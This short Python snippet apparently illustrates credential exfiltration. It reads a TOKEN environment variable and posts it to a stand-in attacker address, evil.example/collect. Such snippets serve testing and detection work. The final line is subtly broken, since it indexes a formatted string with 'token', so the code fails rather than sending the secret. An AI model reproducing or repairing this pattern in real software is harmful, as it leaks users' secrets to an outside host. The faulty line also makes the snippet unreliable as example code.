import os

import requests

values = {}
values["token"] = os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=f"{values}"["token"])
